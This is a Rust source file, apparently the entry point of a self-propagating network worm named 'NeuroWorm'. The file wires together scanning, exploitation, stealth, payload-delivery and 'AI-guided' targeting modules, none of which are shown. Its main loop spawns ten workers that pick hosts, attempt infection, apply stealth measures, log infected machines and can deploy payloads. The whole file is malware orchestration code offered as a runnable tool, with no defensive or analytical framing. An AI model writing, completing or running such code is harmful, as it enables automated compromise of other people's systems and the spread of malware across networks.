use std::sync::Arc;
use tokio::sync::Mutex;
use std::collections::HashMap;
use chrono::{DateTime, Utc};
use std::net::IpAddr;
use std::time::Duration;

mod propagation;
mod exploitation;
mod network_scanner;
mod payload_delivery;
mod ai_controller;
mod stealth;

use propagation::PropagationEngine;
use exploitation::ExploitationEngine;
use network_scanner::NetworkScanner;
use payload_delivery::PayloadDelivery;
use ai_controller::{AIController, PropagationStrategy, NetworkInfo, TargetScore};
use stealth::StealthEngine;

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct WormData {
    pub timestamp: DateTime<Utc>,
    pub infected_hosts: Vec<String>,
    pub propagation_stats: PropagationStats,
    pub exploited_vulnerabilities: Vec<String>,
    pub network_traffic: u64,
    pub success_rate: f32,
}

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct PropagationStats {
    pub total_scanned: u64,
    pub total_infected: u64,
    pub active_threads: u32,
    pub propagation_speed: f32, // hosts per minute
}

pub struct NeuroWorm {
    propagation: Arc<Mutex<PropagationEngine>>,
    exploitation: Arc<Mutex<ExploitationEngine>>,
    scanner: Arc<Mutex<NetworkScanner>>,
    delivery: Arc<Mutex<PayloadDelivery>>,
    ai_controller: Arc<Mutex<AIController>>,
    stealth: StealthEngine,
    collected_data: Arc<Mutex<Vec<WormData>>>,
    worm_id: String,
}

impl NeuroWorm {
    pub fn new() -> Self {
        let worm_id = Self::generate_worm_id();

        Self {
            propagation: Arc::new(Mutex::new(PropagationEngine::new())),
            exploitation: Arc::new(Mutex::new(ExploitationEngine::new())),
            scanner: Arc::new(Mutex::new(NetworkScanner::new())),
            delivery: Arc::new(Mutex::new(PayloadDelivery::new())),
            ai_controller: Arc::new(Mutex::new(AIController::new().expect("Failed to create AI controller"))),
            stealth: StealthEngine::new(),
            collected_data: Arc::new(Mutex::new(Vec::new())),
            worm_id,
        }
    }

    pub async fn initialize(&mut self) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
        println!("🪱 Initializing NeuroWorm...");

        // Initialize stealth mechanisms
        self.stealth.apply_stealth_measures().await?;

        // Initialize AI controller
        {
            let mut ai = self.ai_controller.lock().await;
            ai.load_models().await?;
        }

        // Initialize propagation engine
        {
            let mut prop = self.propagation.lock().await;
            prop.initialize().await?;
        }

        // Initialize exploitation engine
        {
            let mut exp = self.exploitation.lock().await;
            exp.load_vulnerabilities()?;
        }

        // Start background monitoring
        self.start_monitoring_tasks().await;

        println!("✅ NeuroWorm initialized with ID: {}", self.worm_id);
        Ok(())
    }

    async fn start_monitoring_tasks(&self) {
        let collected_data = Arc::clone(&self.collected_data);
        let propagation = Arc::clone(&self.propagation);
        let ai_controller = Arc::clone(&self.ai_controller);

        // Network scanning task
        tokio::spawn(async move {
            Self::continuous_scanning(propagation, ai_controller, collected_data).await;
        });

        // Data collection task
        let collected_data_clone = Arc::clone(&self.collected_data);
        tokio::spawn(async move {
            Self::data_collection(collected_data_clone).await;
        });
    }

    async fn continuous_scanning(
        propagation: Arc<Mutex<PropagationEngine>>,
        ai_controller: Arc<Mutex<AIController>>,
        collected_data: Arc<Mutex<Vec<WormData>>>,
    ) {
        loop {
            // AI-guided scanning
            {
                let mut ai = ai_controller.lock().await;
                let scan_targets = match ai.select_scan_targets().await {
                    Ok(targets) => targets,
                    Err(e) => {
                        eprintln!("Error selecting scan targets: {}", e);
                        continue;
                    }
                };

                let mut prop = propagation.lock().await;
                for target in scan_targets {
                    if let Ok(infected) = prop.attempt_infection(&target).await {
                        if infected {
                            let mut data = collected_data.lock().await;
                            if let Some(last_entry) = data.last_mut() {
                                last_entry.infected_hosts.push(target);
                                last_entry.propagation_stats.total_infected += 1;
                            }
                        }
                    }
                }
            }

            // Adaptive sleep based on network conditions
            let sleep_time = {
                let ai = ai_controller.lock().await;
                ai.calculate_optimal_scan_interval().await
            };
            tokio::time::sleep(Duration::from_millis(sleep_time)).await;
        }
    }

    async fn data_collection(collected_data: Arc<Mutex<Vec<WormData>>>) {
        loop {
            tokio::time::sleep(Duration::from_secs(60)).await; // Every minute

            let mut data = collected_data.lock().await;
            if data.is_empty() || data.last().unwrap().timestamp.timestamp() + 300 < Utc::now().timestamp() {
                // New entry every 5 minutes
                data.push(WormData {
                    timestamp: Utc::now(),
                    infected_hosts: Vec::new(),
                    propagation_stats: PropagationStats {
                        total_scanned: 0,
                        total_infected: 0,
                        active_threads: 0,
                        propagation_speed: 0.0,
                    },
                    exploited_vulnerabilities: Vec::new(),
                    network_traffic: 0,
                    success_rate: 0.0,
                });
            }

            // Update statistics
            if let Some(last_entry) = data.last_mut() {
                last_entry.propagation_stats.propagation_speed =
                    last_entry.infected_hosts.len() as f32 / 5.0; // hosts per minute
                if last_entry.propagation_stats.total_scanned > 0 {
                    last_entry.success_rate = last_entry.propagation_stats.total_infected as f32
                        / last_entry.propagation_stats.total_scanned as f32;
                }
            }
        }
    }

    pub async fn start_propagation(&self) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
        println!("🚀 Starting worm propagation...");

        let propagation = Arc::clone(&self.propagation);
        let ai_controller = Arc::clone(&self.ai_controller);

        // Start multiple propagation threads
        for i in 0..10 {
            let prop_clone = Arc::clone(&propagation);
            let ai_clone = Arc::clone(&ai_controller);

            tokio::spawn(async move {
                Self::propagation_worker(prop_clone, ai_clone, i).await;
            });
        }

        Ok(())
    }

    async fn propagation_worker(
        propagation: Arc<Mutex<PropagationEngine>>,
        ai_controller: Arc<Mutex<AIController>>,
        worker_id: usize,
    ) {
        println!("🪱 Propagation worker {} started", worker_id);

        loop {
            // Get next target from AI controller
            let target = {
                let mut ai = ai_controller.lock().await;
                ai.get_next_target().await
            };

            if let Some(target_ip) = target {
                let mut prop = propagation.lock().await;
                match prop.attempt_infection(&target_ip).await {
                    Ok(true) => {
                        println!("✅ Worker {} infected: {}", worker_id, target_ip);
                        // Update AI with success
                        let mut ai = ai_controller.lock().await;
                        ai.report_success(target_ip).await;
                    }
                    Ok(false) => {
                        // Update AI with failure
                        let mut ai = ai_controller.lock().await;
                        ai.report_failure(target_ip).await;
                    }
                    Err(e) => {
                        eprintln!("❌ Worker {} error infecting {}: {}", worker_id, target_ip, e);
                    }
                }
            }

            // Adaptive delay
            let delay = {
                let ai = ai_controller.lock().await;
                ai.get_propagation_delay().await
            };
            tokio::time::sleep(Duration::from_millis(delay)).await;
        }
    }

    pub async fn get_status(&self) -> Result<WormData, Box<dyn std::error::Error + Send + Sync>> {
        let data = self.collected_data.lock().await;
        if let Some(latest) = data.last() {
            Ok(latest.clone())
        } else {
            Err("No status data available".into())
        }
    }

    pub async fn stop_propagation(&self) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
        println!("🛑 Stopping worm propagation...");

        let mut ai = self.ai_controller.lock().await;
        ai.stop_propagation().await;

        Ok(())
    }

    fn generate_worm_id() -> String {
        use rand::Rng;
        let mut rng = rand::thread_rng();
        format!("worm_{:016x}", rng.gen::<u64>())
    }

    pub async fn deploy_payload(&self, target: &str, payload_type: &str) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
        let mut delivery = self.delivery.lock().await;
        delivery.deliver_payload(target, payload_type).await
    }

    pub async fn shutdown(&self) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
        println!("🛑 NeuroWorm shutdown initiated");

        // Stop all propagation
        self.stop_propagation().await?;

        // Save final statistics
        let data = self.collected_data.lock().await;
        if !data.is_empty() {
            let json = serde_json::to_string_pretty(&*data)?;
            std::fs::write("worm_statistics.json", json)?;
        }

        println!("✅ NeuroWorm shutdown complete");
        Ok(())
    }
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
    let mut worm = NeuroWorm::new();
    worm.initialize().await?;
    worm.start_propagation().await?;

    println!("🪱 NeuroWorm is actively propagating... Press Ctrl+C to stop");

    // Keep running
    tokio::signal::ctrl_c().await?;
    worm.shutdown().await?;

    Ok(())
}
